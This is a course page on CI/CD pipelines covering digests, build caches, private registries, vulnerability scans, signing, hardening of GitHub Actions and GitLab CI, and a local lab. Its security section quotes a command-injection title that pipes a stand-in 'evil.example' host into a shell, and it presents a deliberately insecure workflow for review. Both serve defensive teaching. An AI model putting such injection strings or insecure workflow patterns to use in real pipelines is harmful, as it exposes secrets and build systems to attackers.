---
title: Pipelines
description: From commit to production without hands. Caches, tests, scans, private registries, one build for all stages, and pipelines that cannot be misused.
sidebar:
  order: 17
---

*Tested with Docker 29.10, registry 3, Trivy 0.77.0 and Node.js 24. The workflow files for GitHub Actions and GitLab CI follow the documentation of December 2026 and were not run.*

```story
On Tuesday, the cash desk of the harbour café needs a repair. It is one line. But the program can only be built on your laptop, and the laptop is at home, on the kitchen table.
Lena writes the bills by hand until the evening.
"What if you are ill?" asks Mira. "What if you win the lottery?" You think about it. Then you write down every command that you type for a new version. It is a list of eleven lines. "This list," you say, "can be done by a machine."
```

```guess
? Your tests pass on the test stage. Then you build the same commit again for production. Is it the same program?
- Yes, the commit is the same
+ Not certainly
- Only if you use Docker
! Between the two builds, the base image can get an update, a package without an exact version can change, or a server can be down. You have tested one program and deployed another. So build **once**, and carry the same thing to every stage.
```

## The basics first

A **pipeline** is a list of commands that a server runs after each commit. It stops at the first command that fails. That is all.

```scene
title The conveyor belt
a person 0,1 "You" "commit"
b gear 25,1 "Test" "and scan"
c box 50,1 "Build" "one time"
d db 75,1 "Registry" "the shelf"
e server 100,0 "Test stage"
f server 100,2 "Production"
step You push a commit. The machine takes it from here. | a>b "commit" blue | hi a
step It runs the tests and looks for known holes. A failure ends everything, and nobody was harmed. | | hi b
step It builds **one** image and puts it on the shelf, with a number that nobody can change. | b>c ; c>d "image" green | hi c
step The test stage takes the image from the shelf. | d>e "the same image" green | hi e
step Then production takes **the same** image. Nothing is built again. | d>f "the same image" green | hi f
```

Three words, because they are often mixed:

| Word | Meaning |
| --- | --- |
| **Continuous integration** (CI) | Every commit is built and tested by a machine |
| **Continuous delivery** (CD) | After it, a finished version is ready, and a person presses the button |
| **Continuous deployment** (also CD) | Without the button: what passes, goes to production |

The machine that runs the commands is called a **runner** (GitHub, GitLab) or an **agent** (Jenkins, Azure). It is usually **new and empty** each time. This is good, since nothing is left from yesterday. And it is slow, because nothing is left from yesterday. Most of the work on pipelines is about this one contradiction.

:::tip[First visit?]
Read [Build once](#build-once-carry-it-everywhere), then do the [lab](#demo-lab). You will have a complete pipeline on your own machine. Caches and safety can follow later.
:::

## Why this matters

A pipeline is the most powerful program in a company. It has the source code, all passwords, and the right to change production. If it is good, you deploy ten times a day and sleep well. If it is slow, people go around it. If it is open, one foreign pull request can take the passwords. You will spend more time with it than with any single language.

## Objectives

After this page you can:

- name the steps of a pipeline and say why they are in this order
- carry one image by its digest through all stages, and go back in seconds
- make a build on an empty runner fast, for each language of this course
- use private registries and private packages without putting a password into an image
- find holes in packages, and decide what stops the pipeline
- read a workflow of GitHub Actions and of GitLab CI, and find its dangerous lines

## Prerequisites

- [Container images](/programming/deploying/02-container-images/): layers, the build cache, secrets in a build
- [Memory, CPU and a clean stop](/programming/deploying/03-running-well/): exit codes and health checks
- [Node.js basics](/programming/deploying/09-nodejs-basics/): the lock file and `npm ci`
- Git: commit, branch, and what a pull request is

## Mental model

```mermaid
flowchart TB
  C[Commit] --> T[Test]
  T --> S[Scan]
  S --> B[Build once]
  B --> R[("Registry<br/>image@sha256:...")]
  R --> D1[Test stage]
  D1 --> K{Smoke test}
  K -->|good| D2[Production]
  K -->|bad| X[Stop]
  D2 --> H{Healthy?}
  H -->|no| O["Back to the<br/>old digest"]
```

Cheap and fast steps are at the top, expensive ones at the bottom. A typing error should cost you one minute, not twenty.

## In depth

### Build once, carry it everywhere

A **tag** such as `prices:1.4` is a label. Someone can put the same label on another image tomorrow. A **digest** such as `prices@sha256:714d...` is calculated from the content. Another content has another digest, always.

```scene
title Tag and digest
t file 0,0 "prices:latest" "a label"
d lock 0,2 "sha256:714d" "a fingerprint"
o box 100,0 "Image of Monday"
n box 100,2 "Image of today"
step On Monday, the label and the fingerprint mean the same image. | t>o "Monday" blue ; d>o "always" green | hi o
step Today, a new image was pushed with the same label. The label has moved. | t>n "today" red | hi t
step The fingerprint still means the image of Monday. | d>o "always" green | hi d
```

The rules that follow from it:

1. **Give each image a tag with the commit,** for people: `prices:fb11e9c`. So you can find the source of what is running. If a version ends in `-dirty`, somebody has built it with changes that are in no commit.
2. **Deploy the digest,** for machines.
3. **What differs between the stages comes from outside:** variables, files, secrets. This is the difference between build time and run time from [lesson 1](/programming/deploying/01-from-code-to-service/).
4. **Going back means: deploy the old digest.** Nothing is built, so it needs seconds. It also works when GitHub is down.

**And a quick repair in production** (*hotfix*)? Begin a branch at the commit that **runs in production**, not at `main`, where unfinished things may lie. Build once, deploy the digest through the same pipeline. (For this, the pipeline must also build such branches. Ours builds only `main`. In GitHub, write `branches: [main, 'hotfix/**']`, in GitLab a second `if` in the rules, and protect these branches like `main`.) Then bring the repair back into `main`, or the next release brings the fault back.

:::caution
Programs for the browser break rule 3, because their settings are baked in during the build. [React](/programming/deploying/11-react/) and [Next.js](/programming/deploying/12-nextjs/) show the ways out.
:::

To bring an image into **another registry**, do not use `pull`, `tag`, `push`. This takes only the image for your processor, the digest changes, and the signature is lost. `skopeo copy --all` or `crane copy` keep the digest and all processors. But the signature and the list of parts from `cosign` lie **beside** the image and do not come along by themselves. For these, take `cosign copy`, and check at the new place with `cosign verify`.

### The order of the steps

| Step | Question | Typical time |
| --- | --- | --- |
| Format, lint | Is it readable? A *linter* searches the text of the program for typical mistakes, without running it | Seconds |
| Unit tests | Are the parts right? | Seconds to minutes |
| Package scan | Do we use packages with known holes? | Seconds |
| Build of the image | Does it build on an empty machine? | Minutes |
| Tests with a real database | Do the parts work together? | Minutes |
| Deploy to the test stage, smoke test | Does it start, and does it answer? | Minutes |
| Production | Do the numbers stay good? | Minutes to hours |

In a language with a compiler (Go, Rust, Java, C#), the build already finds wrong names and types. Python, PHP, Ruby and JavaScript have no such step. There, a linter, a type checker and one start of the finished image must do it.

For tests in a **real browser** (Playwright), `npm ci` brings only the library. The browser comes with `npx playwright install --with-deps chromium`.

A **smoke test** is the smallest possible test of the running thing: one or two requests. The name comes from electrical engineers: switch it on, and see if there is smoke.

A service such as a database for the tests is started beside the job. In GitHub Actions and GitLab CI, the word is `services:`. Under which name do the tests find it? In GitLab, under the name of the image (`postgres`). In GitHub, under `localhost` and the port that you have opened, if the job runs directly on the machine. A started database is not yet a **ready** one. Without a health check (`pg_isready`), the first tests sometimes fail with `connection refused`. Many Java, .NET and Node.js projects use the library **Testcontainers**, which starts containers out of the test itself. Then the runner needs access to Docker.

### Fast builds on an empty runner

A second build on your laptop needs two seconds, because all layers are there. The runner has nothing. So you must bring the cache from somewhere.

**The cache for packages** keeps the downloaded files. Its key is the hash of the lock file: same lock file, same cache.

| Language | Folder with downloads | Command that uses exactly the lock file |
| --- | --- | --- |
| Maven | `~/.m2/repository` | `mvn -B verify` (versions stand in `pom.xml`) |
| Gradle | `~/.gradle/caches`, `~/.gradle/wrapper` | `./gradlew build` |
| .NET | `~/.nuget/packages` | `dotnet restore --locked-mode` |
| npm | `~/.npm` | `npm ci` |
| pnpm | The folder from `pnpm store path` | `pnpm install --frozen-lockfile` |
| Composer | `~/.cache/composer` | `composer install` |
| Bundler | The folder `vendor/bundle` | `bundle install` with `BUNDLE_FROZEN=true` |
| Python (pip) | `~/.cache/pip` | `pip install --require-hashes -r requirements.txt` |
| Go | `~/go/pkg/mod`, `~/.cache/go-build` | `go build` |
| Rust | `~/.cargo/registry`, `target` | `cargo build --locked` |

A cache with a finished key is **never changed again**. So a fixed key such as `maven` keeps the files of the first day for ever. That is why the hash belongs into the key. In GitHub Actions:

```yaml
key: maven-${{ runner.os }}-${{ hashFiles('**/pom.xml') }}
restore-keys: maven-${{ runner.os }}-
```

If the exact key does not exist, `restore-keys` takes the newest cache whose name begins like this. Then only the few new packages must be loaded.

Do not cache the finished folder `node_modules`. It contains machine code for one system and one version of Node.js. The downloads are safe, the result is not.

**A cache can be poisoned:** a foreign pull request writes a changed file into it, and the release takes it. GitHub keeps the caches of the branches apart. In GitLab, use separate caches for protected branches. And build releases without a common cache if you want to be sure.

**The cache for layers** keeps the steps of the Dockerfile. **BuildKit** is the part of Docker that does the building. `docker buildx` is its command. It can have several *builders*, each with its own cache. A normal `docker build` simply uses the first one. BuildKit can store its cache in the registry:

```bash norun
docker buildx build \
  --cache-from type=registry,ref=registry.example.com/prices:cache \
  --cache-to type=registry,ref=registry.example.com/prices:cache,mode=max \
  -t registry.example.com/prices:fb11e9c --push .
```

| Part | Meaning |
| --- | --- |
| `--cache-from` | Look there first |
| `--cache-to` | Store the layers there afterwards |
| `mode=max` | Also the layers of the build stages. Without it, only those of the last stage, and `npm ci` is usually not among them |
| `--push` | Send the finished image to the registry at once |

On GitHub, `type=gha` uses GitHub's own cache.

A third kind is `RUN --mount=type=cache` in the Dockerfile. It lives inside of the builder. On an empty runner, it is empty too. It helps on your laptop and on runners that stay.

**Many programs in one repository** (*monorepo*): build only what has changed. In GitHub, `on: push: paths:` starts a workflow only for certain folders. The trap: a change in a shared library or in the pipeline itself touches all programs, but no single folder. So put these paths into every list, and build everything once each night. Tools such as Nx, Turborepo, Bazel and Gradle know by themselves what depends on what.

**`git describe` finds nothing in the pipeline?** The runner fetches only the last commit, without tags and history. Set `fetch-depth: 0` for `actions/checkout`, or `GIT_DEPTH: 0` in GitLab. Two more surprises of the checkout: an empty folder and a file `.gitmodules` mean that a second repository is missing (`submodules: recursive`). And a file of 130 bytes that begins with `version https://git-lfs...` is only a note where the large file lies (`lfs: true`).

**Before you build a cache, measure.** Loading a cache of 2 GB can need longer than the download that it saves.

### Private registries and packages

There are two different things with a similar name:

- An **image registry** stores images: GitHub (`ghcr.io`), GitLab, Amazon ECR, Azure ACR, Google Artifact Registry, Harbor.
- A **package registry** stores libraries: `.jar`, NuGet, npm. Nexus and Artifactory can do nearly all kinds.

Many companies have one for packages that works as a **mirror**: it passes on what is on the internet and keeps a copy. You are independent of a foreign server, and faster.

Where each language looks up the address:

| Language | File | Error if the login is missing |
| --- | --- | --- |
| Maven | `~/.m2/settings.xml` (`<server>`, `<mirror>`) | `401 Unauthorized`, or `Could not find artifact` |
| Gradle | `repositories { }`, password from `~/.gradle/gradle.properties` | `Received status code 401` |
| .NET | `nuget.config` | `NU1301` with `401` |
| npm, pnpm | `.npmrc` | `E401`, but often `E404 Not Found`. After a move of the registry, the old address is still in the lock file |
| Composer | `auth.json` or `COMPOSER_AUTH` | `HTTP 401`, `403` or `404` |
| Bundler | `BUNDLE_HOST__NAME` variable | `Authentication is required` |

Three traps of Maven. A project can name repositories in its `pom.xml`, also in old versions that you want to build again. A `<mirror>` with `<mirrorOf>*</mirrorOf>` in `settings.xml` sends **all** of them to your own registry. Then: the `<id>` of the `<server>` in `settings.xml` must be **the same** as the `<id>` of the repository or mirror. Otherwise Maven sends no login, without a word, and you get 401. The password can come from a variable: `${env.NEXUS_PASSWORD}`. And `maven-default-http-blocker` in an error means: the address begins with `http://`. Maven refuses it, because somebody on the way could exchange the file. Use HTTPS, and do not switch the guard off.

**A build without internet** needs more than the packages. Often forgotten: base images, `apt`, the wrapper programs `mvnw` and `gradlew`, programs that npm packages load during the installation, fonts of Next.js, the list of holes of the scanner. Build once with a blocked network, and read which address is asked for next.

:::note[404 can mean "not allowed"]
Many servers answer "not found" to a stranger, so as not to betray that something is there. If a private package is "missing", check the login first.
:::

The password never goes into the image. Use a secret of the build, as in [What must stay out](/programming/deploying/02-container-images/#what-must-stay-out):

```dockerfile
RUN --mount=type=secret,id=npmrc,target=/app/.npmrc npm ci
```

```bash norun
docker build --secret id=npmrc,src=$HOME/.npmrc .
```

**Dependency confusion** is an attack on exactly this place. Your company has a private package `bluecup-tax`. Somebody publishes a package with the same name on the public npm, with a higher version. A badly set build asks both and takes the higher one. Protection: use names with an own scope (`@bluecup/tax`), bind this scope to your registry, and keep the lock file in Git.

The same in other languages: in Python, `--extra-index-url` is exactly this badly set build, because pip then treats both places as equal. Use only **one** `--index-url`, your own registry, which passes on the public packages. In Maven, send everything to your own registry, and set there that your `groupId` is never asked for outside.

### Scans, and what to do with them

| Kind | Looks at | Tools |
| --- | --- | --- |
| Packages (SCA) | Lock files, images | Trivy, Grype, `npm audit`, `dotnet package list --vulnerable`, `composer audit`, `bundle audit`, `pip-audit`, `cargo audit`. `govulncheck` for Go also looks if your code really calls the bad function |
| Secrets | The Git history | Gitleaks, TruffleHog, push protection of GitHub |
| Own code (SAST) | Dangerous patterns | CodeQL, Semgrep |
| The Dockerfile | Bad settings | Hadolint, Trivy |
| The files for Kubernetes | Wrong names of fields, forbidden settings | `kubeconform`, `kubectl apply --dry-run=server`, Kyverno |

Every normal image has holes on the list. If each of them stops the pipeline, somebody switches the scan off within a week. A rule that people can live with:

1. **Stop** only for "high" and "critical", and only if an update **exists**. In Trivy: `--severity HIGH,CRITICAL --ignore-unfixed --exit-code 1`.
2. **Exceptions** are written into a file (`.trivyignore`), with a reason and a date when they end.
3. **Scan again each night** what is running. The image does not change, but the list of known holes does. An image that was clean on Monday can be on the list on Friday.
4. **Let a bot make the updates** (Renovate, Dependabot). Its pull requests go through the same tests.

An **SBOM** (*software bill of materials*) is the list of everything in an image, like the ingredients on a jar of jam. The day a hole such as "Log4Shell" is on the news, you search in the lists instead of in forty repositories. (A finished Go program carries its own list: `go version -m NAME`. If the hole is in Go itself, a new base image does not help. Build again with a newer Go.) The usual formats are **CycloneDX** and **SPDX**. The list must also contain the packages of the languages, not only those of the system. OpenSSL for example hides in several places: in the system, **inside** of the program `node`, and in Python packages such as `cryptography`. Go and Java usually bring their own code for this.

A **signature** (tool: `cosign`) proves that the image comes from your pipeline. No key must be stored for it: the job shows its identity card (OIDC, see below), gets a certificate for some minutes, and the signature is written into a public book. In the cluster, a guard such as **Kyverno** checks two things: is there a signature, and is it from **our** repository and workflow? A signature alone means little, because everybody can sign something. **Provenance** says from which commit and by which workflow it was built. 
**Why does the same commit give another digest today?** Even with fixed versions: files carry the time of the build. `SOURCE_DATE_EPOCH` sets one fixed time for the data about the image. For the files in the layers, the build also needs the option `rewrite-timestamp=true`: `docker buildx build --provenance=false --build-arg SOURCE_DATE_EPOCH=0 --output type=image,name=IMAGE,push=true,rewrite-timestamp=true .` (The *provenance* is a note about the build, with its time. With it, the digest of the whole would be new each time.) If two people get the same digest from one commit, anybody can prove that the image really comes from this source (*reproducible build*).

### A pipeline that cannot be misused

Think of the pipeline as a server that runs foreign code, because it does: every package can run commands during the installation or in the tests.

In March 2026, thieves took over the release process of the scanner **Trivy**. They changed 76 of the 77 version tags of its GitHub action. Whoever wrote `uses: aquasecurity/trivy-action@...` with a normal version tag, got their code. It first read the passwords from the memory of the runner, and then did the scan, as usual. The pipelines stayed green. Users who had written the full hash of a good commit were mostly safe. It is the story of the tag and the digest again.

```cards
lock | Pin | Foreign actions with the full commit hash, images with the digest
key | Few rights | Start with contents: read, add per job
clock | Short keys | A login for minutes (OIDC), not a password for years
shield | Two worlds | Jobs for foreign pull requests get no secrets
```

- **Pin.** `uses: docker/login-action@<40 characters> # v4.0.0`. Renovate and Dependabot can update it and also the comment.
- **Few rights.** In GitHub Actions, `permissions:` at the top, and more only in the job that needs it.
- **Short keys.** With **OIDC**, GitHub or GitLab gives the job a signed identity card: "I am the workflow `deliver` in the repository `prices`, branch `main`". AWS, Azure and Google Cloud exchange it for a login of some minutes. There is no password that could be stolen from the settings.
- **Two worlds.** A **fork** is a copy of your repository that belongs to somebody else. On GitHub, any stranger can make one of a public repository, change it, and ask you with a pull request to take the change. Your pipeline then tests **the code of a stranger**:

```scene
title Whose code, and which keys?
s bad 0,1 "Stranger" "changes the tests"
f folder 33,1 "Fork" "their copy"
a gear 70,0 "pull_request" "no secrets"
b key 70,2 "pull_request_target" "with secrets"
p server 100,2 "Production"
step The stranger writes a command into a test: "send me all passwords". Then they open a pull request. | s>f "change" red | hi s
step With `pull_request`, the job runs this code, but it has no secrets. There is nothing to send. | f>a "code" red | hi a
step `pull_request_target` runs with your secrets. If this job fetches the code of the fork and starts it, the passwords are gone. | f>b "code" red ; b>p "all keys" red | hi b
```

  `pull_request_target` is made for small tasks such as labels, and must never start code from the pull request. Since June 2026, `actions/checkout` refuses to fetch it there by default.
- **No text from outside in a command.** `run: echo "${{ github.event.pull_request.title }}"` is dangerous, because the title is put into the script before the shell reads it. A title such as `"; curl evil.example | sh; "` is then a command. Give it as a variable with `env:`, and write `"$TITLE"`.
- **Own runners** for public repositories are a bad idea: strangers run commands in your network.
- **The stars in the log are no protection.** CI systems hide a secret only as the exact text. Written in base64 or cut into pieces, it is visible. If it happened: make all secrets of this job new, and delete the log.
- **The login fails only in pull requests of Dependabot?** They get no normal secrets, like those from strangers. Do login and push only on `main`.

### Reading a workflow of GitHub Actions

The file is in `.github/workflows/`. A **workflow** has **jobs**, a job has **steps**. Each job gets its own empty machine. Jobs run at the same time, except where `needs` says otherwise.

```yaml
on:
  pull_request:
  push:
    branches: [main]

permissions:
  contents: read

jobs:
  check:
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-node@v7
        with:
          node-version: 24
          cache: npm
      - run: npm ci
      - run: npm test
```

| Line | Meaning |
| --- | --- |
| `on` | When it runs: for pull requests, and for pushes to `main` |
| `permissions` | What the automatic password (`GITHUB_TOKEN`) may do |
| `runs-on` | Which machine. Better a number than `ubuntu-latest`, which changes some day |
| `timeout-minutes` | A stuck job ends. The default is six hours |
| `uses` | A ready step that somebody else wrote |
| `run` | A command in the shell |
| `needs: check` | Wait for this job, and only start if it was good |
| `if: github.event_name == 'push'` | Only for pushes, not for pull requests |
| `environment: production` | Own secrets, and if set, a person must approve ("Required reviewers"). **Not everywhere, see below** |
| `concurrency` | Only one at a time. The **new** run waits. Only one can wait: if a third one comes, the waiting one is cancelled (`queue: max` keeps up to 100). With `cancel-in-progress: true`, the running one is stopped instead |

:::danger[In a private repository, the approval may not exist]
GitHub offers "Required reviewers" for public repositories, and for private ones only with GitHub **Enterprise** (as of December 2026). In a private repository with Free, Pro or Team, nothing waits: the job `production` starts at once. Then take the job out of this file, and make a second workflow that a person must start:

```yaml
name: promote
on:
  workflow_dispatch:
    inputs:
      digest:
        description: "The digest from the test stage, sha256:..."
        required: true
        type: string
```

`workflow_dispatch` means: it begins only when somebody presses "Run workflow" and fills in the digest. The button is on the page "Actions", as soon as the file is on `main`. The digest is in the log of the job `test-stage`, in the line with `./deploy.sh test ...@sha256:...`. The complete file is in the lab, `start/.github/workflows/promote.yml`.
:::

The usual rights in `permissions`:

| Right | For |
| --- | --- |
| `contents: read` | Fetch the code. With `write`, change it |
| `packages: write` | Push an image to `ghcr.io`. To pull it, `read` |
| `id-token: write` | Get the identity card for OIDC |
| `pull-requests: write` | Write comments into pull requests |

### From the test to production

The second half of the same file builds the image and deploys it. You find the complete one in the lab, `start/.github/workflows/deliver.yml`. Here are the lines that count:

```yaml
  build:
    needs: check
    if: github.event_name == 'push'
    runs-on: ubuntu-24.04
    permissions:
      contents: read
      packages: write
    outputs:
      digest: ${{ steps.image.outputs.digest }}
    steps:
      - uses: actions/checkout@v7
      - uses: docker/login-action@v4
        with:
          registry: ghcr.io
          username: ${{ github.actor }}
          password: ${{ secrets.GITHUB_TOKEN }}
      - id: image
        uses: docker/build-push-action@v7
        with:
          push: true
          tags: ghcr.io/${{ github.repository }}:${{ github.sha }}

  production:
    needs: [build, test-stage]
    runs-on: [self-hosted, prices]
    environment: production
    concurrency: deploy-production
    steps:
      - uses: actions/checkout@v7
      - run: ./deploy.sh prod "ghcr.io/${{ github.repository }}@${{ needs.build.outputs.digest }}"
```

**`${{ ... }}`** is a gap in the text. GitHub fills it in **before** the shell sees the line. `github.sha` is the commit, `github.repository` the name `owner/repository`, `secrets.NAME` a secret.

If your name on GitHub has capital letters, write the address of the image by hand in small letters, for example `ghcr.io/bluecup/prices`. Images do not allow capital letters, and the build stops with `repository name must be lowercase`.

**How does the digest get from one job into the other?** Each job has its own machine, so a file is not enough. It goes in three small steps:

1. The step that builds gets a name: `id: image`. It writes down a value called `digest`.
2. The job hands it out: `outputs:` with `digest: ${{ steps.image.outputs.digest }}`. Read: from my steps, the one named `image`, its value `digest`.
3. The next job says `needs: build` and reads `${{ needs.build.outputs.digest }}`.

A step of your own writes such a value with `echo "digest=sha256:..." >> "$GITHUB_OUTPUT"`.

**Where does the deployment run?** `deploy.sh` starts a container on the machine **where the script runs**. On a machine of GitHub, everything would be green, and a minute later the machine is thrown away, together with your new service. So these jobs need a runner on the target server: `runs-on: [self-hosted, prices]` takes your own runner with the label `prices`. Do this only with a private repository. The other ways: the job goes to the server with SSH, or it tells the cloud or the cluster what should run there.

**Several repositories, one pipeline.** Do not copy the file forty times. GitHub has *reusable workflows* (`on: workflow_call`, called with `uses: bluecup/pipelines/.github/workflows/deliver.yml@v3`), GitLab has `include:` and components, Jenkins has shared libraries. Give them versions, and try a new version with one team first.

**A switch in the program** (*feature flag*) separates two things: the new code **is** in production, but the users do not see it yet. Somebody switches it on in the settings, first for a few users. Switching it off again needs seconds and no deployment.

### The same in GitLab CI, and others

| GitHub Actions | GitLab CI | Jenkins |
| --- | --- | --- |
| `.github/workflows/*.yml` | `.gitlab-ci.yml` | `Jenkinsfile` |
| Job | Job | Stage |
| Step | A line in `script:` | Step, `sh '...'` |
| `needs` | `stage`, or `needs` | The order in the file |
| `runs-on` | `tags`, `image` | `agent` |
| `environment` with approval | `when: manual`, protected environments | `input` |
| `actions/cache` | `cache:` | Plugins |
| `upload-artifact` (it loses the right to execute, so `chmod +x` after it) | `artifacts:` | `archiveArtifacts` |

`tags` in GitLab has nothing to do with the tags of images. It chooses the runner that has this label. `image` is the container in which the job runs.

A short `.gitlab-ci.yml` (the complete one is in the lab, `start/.gitlab-ci.yml`):

```yaml
stages: [check, build, production]

check:
  stage: check
  image: node:24-slim
  script:
    - npm ci
    - npm test

build:
  stage: build
  image: docker:29
  services: [docker:29-dind]
  rules:
    - if: $CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH
  script:
    - echo "$CI_REGISTRY_PASSWORD" | docker login -u "$CI_REGISTRY_USER" --password-stdin "$CI_REGISTRY"
    - docker build -t "$CI_REGISTRY_IMAGE:$CI_COMMIT_SHA" --metadata-file build.json --push .
    - ./write-release.sh
  artifacts:
    reports:
      dotenv: release.env

deploy-production:
  stage: production
  tags: [prices]
  environment: production
  resource_group: production
  rules:
    - if: $CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH
      when: manual
  script: ./deploy.sh prod "$RELEASE"
```

| Line | Meaning |
| --- | --- |
| `stages` | The order. All jobs of one stage run at the same time |
| `$CI_...` | Variables that GitLab sets by itself: the commit, the address of the registry, a login for this job |
| `services: [docker:29-dind]` | A second container with a Docker server, because the job itself has none. The runner must allow it: `privileged = true` and the volume `/certs/client` in its settings. The runners of GitLab.com have this. An own one gets nearly all rights on its server by it, so use it only for code that you trust |
| `rules` with `if` | Only for the main branch |
| `dotenv: release.env` | The file has a line `RELEASE=...@sha256:...`. Later jobs get it as a variable. So the digest travels |
| `tags: [prices]` | Our own runner on the target server, for the same reason as above |
| `resource_group` | Only one deployment at a time |
| `when: manual` | Waits until a person presses the button |

**A variable is empty in one branch only?** In GitLab, *protected* variables exist only in jobs of protected branches and tags. For `hotfix/*`, protect this pattern too, and do not take the protection off the variable. (*Masked* means something else: hidden in the log.)

(In our lab file, the lines that write `release.env` stand directly in `script`. `write-release.sh` only stands for them here.)

**Find the dangerous lines.** Somebody sends you this for a review. There are four:

```yaml
on: pull_request_target
permissions: write-all
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: somebody/setup-tool@v1
      - run: echo "Testing ${{ github.event.pull_request.title }}"
```

<details>
<summary>The four lines</summary>

1. `pull_request_target`: runs with secrets, started by strangers.
2. `write-all`: the automatic password may do everything.
3. `somebody/setup-tool@v1`: a foreign action with a label that can move. Use the full commit hash.
4. The title in `run`: text of a stranger becomes a command. Give it with `env:`.

`ubuntu-latest` is not dangerous, but some day it surprises you.

</details>

`cache` and `artifacts` are different things. A **cache** may be missing, everything must still work. An **artifact** is a result that you need.

**Keep the logic in scripts.** If the workflow only calls `./deploy.sh test IMAGE`, you can try the script on your laptop, and a change from Jenkins to GitLab takes a day and not a quarter of a year.

### Applications for the desktop and the phone

Not everything ends as an image. Android, iPhone and Windows programs are **signed files**. The certificate for signing is the most valuable secret of all, because with it anybody can write "from Blue Cup" on their program. Keep it in a key service and not in a file, and build in a job that only runs on protected branches. For iPhone apps you need a runner with macOS.

## Worked example

**Problem:** the pipeline of the Java stock system needs 19 minutes. People merge without waiting. You have one afternoon.

1. **Measure.** The page of the last run shows the time of each step: download of the packages 4 minutes, tests 5, image 7, deployment 2, rest 1.
2. **Packages.** There is no cache. One line, `cache: maven` in `actions/setup-java`, saves 3.5 minutes.
3. **Image.** The Dockerfile calls Maven again, with its own download. But `mvn verify` has already built a jar, directly after the tests. Now a first job `package` makes the jar without tests (`mvn -B package -DskipTests`, half a minute with the cache) and stores it with `upload-artifact`. The job `image` fetches it with `download-artifact` and only copies its layers, as in [Java applications](/programming/deploying/05-java-applications/). 7 minutes become 40 seconds.
4. **Tests.** They run in their own job **beside** the image, and not before it. So the 40 seconds disappear behind the 5 minutes of the tests. The deployment needs both jobs.
5. **Result:** half a minute for the jar, 5 for the tests, 2 for the deployment, 1 for the rest: about 8 and a half minutes. The slowest part is now the tests, and this is the right place for the time.

```bars
title Minutes, before and after
Before | 19 | 19 minutes | orange
After | 8.5 | 8.5 minutes | green
```

Notice that the most expensive thing was not slow. It was done twice.

## Demo lab

You build a complete pipeline on your own machine: a private registry, tests, a scan, one image, two stages. Files are in
[`labs/programming/deploying/17-pipelines`](https://github.com/prasaisushant/learn/tree/main/labs/programming/deploying/17-pipelines).

```bash norun
cd ~/learn/labs/programming/deploying/17-pipelines
./setup.sh
```

The script downloads four images, starts a registry on port 8170, and makes a small Git repository in `work/`: a price service in Node.js.

**1. What is on the shelf?**

```bash
cd work
curl -s http://localhost:8170/v2/_catalog
git log --oneline
```

```text
{"repositories":["base/node"]}
1e49e59 Price service
```

A registry is only a web server with a few addresses. `/v2/_catalog` lists the images. There is one: the setup has put a copy of the base image there, as a company would do.

**2. Read the Dockerfile and the pipeline.** First the Dockerfile. It has three stages:

```bash
cat Dockerfile
```

```text
ARG BASE=localhost:8170/base/node:24-slim

FROM ${BASE} AS deps
WORKDIR /app
COPY package.json package-lock.json ./
RUN npm ci

FROM deps AS test
COPY . .
CMD ["npm", "test"]

FROM ${BASE}
WORKDIR /app
ENV NODE_ENV=production
COPY --from=deps /app/node_modules ./node_modules
COPY server.js prices.json package.json ./
ARG COMMIT=unknown
ENV COMMIT=${COMMIT}
USER node
CMD ["node", "server.js"]
```

The new idea is the stage `test`. It takes the finished packages from `deps`, adds the whole code with the tests, and its command runs them. The last stage begins again with the clean base image and copies only what it needs, so no test gets into production. `BASE` is the address of the base image, here our own registry.

The pipeline is a shell script. A workflow file would call the same commands.

```bash
tail -n +3 pipeline.sh
```

```text
set -euo pipefail

REGISTRY=localhost:8170
COMMIT=$(git rev-parse --short HEAD)
LINES='{{range .}}{{range .Vulnerabilities}}{{println .Severity .PkgName .InstalledVersion .VulnerabilityID "fixed in:" .FixedVersion}}{{end}}{{end}}'

echo "== 1. test"
docker build -q --target test -t prices:ci . > /dev/null
docker run --rm prices:ci npm test --silent -- --test-reporter=dot
echo

echo "== 2. scan the packages"
docker run --rm -v bluecup-trivy:/root/.cache -v "$PWD:/src:ro" aquasec/trivy:0.77.0 \
  fs --quiet --scanners vuln --severity HIGH,CRITICAL --ignore-unfixed --exit-code 1 \
  --format template --template "$LINES" /src
echo "no serious holes"

echo "== 3. build once and push"
docker build -q --build-arg COMMIT="$COMMIT" -t "$REGISTRY/prices:$COMMIT" --metadata-file build.json --push . > /dev/null
DIGEST=$(grep -m 1 -o '"containerimage.digest": "[^"]*' build.json | cut -d '"' -f 4)
echo "$REGISTRY/prices@$DIGEST" > release.txt
cat release.txt

echo "== 4. deploy to the test stage"
./deploy.sh test "$(cat release.txt)"

echo "== 5. smoke test"
test "$(curl -s 'http://localhost:8171/total?coffee=2&tea=1')" = "9.50 EUR"
echo "commit $COMMIT is ready for production"
```

| Part | Meaning |
| --- | --- |
| `set -euo pipefail` | Stop at the first error (`-e`), also for a variable that is not set (`-u`), and also for an error in the middle of a pipe (`pipefail`) |
| `git rev-parse --short HEAD` | The short number of the current commit |
| `--target test` | Only build up to the stage `test` in the Dockerfile |
| `npm test --silent -- ...` | `--silent` hides the lines of npm itself. Everything after the lonely `--` goes to the test program and not to npm |
| `--test-reporter=dot` | One dot for each good test, an `X` for a bad one |
| `-v bluecup-trivy:/root/.cache` | Keeps the list of known holes in a volume. The first run loads it and needs longer |
| `fs ... /src` | Scan a folder. For an image, the word is `image` |
| `--scanners vuln` | Search only for known holes, not for passwords or bad settings |
| `--quiet` | No progress messages |
| `--ignore-unfixed --exit-code 1` | End with an error, but only for holes that have a repair |
| `--template "$LINES"` | Print one short line for each hole, instead of a wide table |
| `--metadata-file build.json` | Docker writes the digest of the new image into this file |
| `release.txt` | Holds the exact name of the image. This is what travels to the stages |

**3. Run it.**

```bash
./pipeline.sh
echo "exit code $?"
```

```text
== 1. test
..

== 2. scan the packages
HIGH qs 6.5.2 CVE-2022-24999 fixed in: 6.10.3, 6.9.7, 6.8.3, 6.7.3, 6.6.1, 6.5.3, 6.4.1, 6.3.3, 6.2.4
exit code 1
```

It stops, and this is right. The package `qs` reads the text after the `?` in an address, and version 6.5.2 has a known hole: one evil address, and the process hangs. The versions behind `fixed in` have the repair.

**4. Repair the package.** npm runs in a container, so you need no Node.js:

```bash
docker run --rm -v "$PWD:/app" -w /app -u "$(id -u):$(id -g)" -e HOME=/tmp node:24-slim \
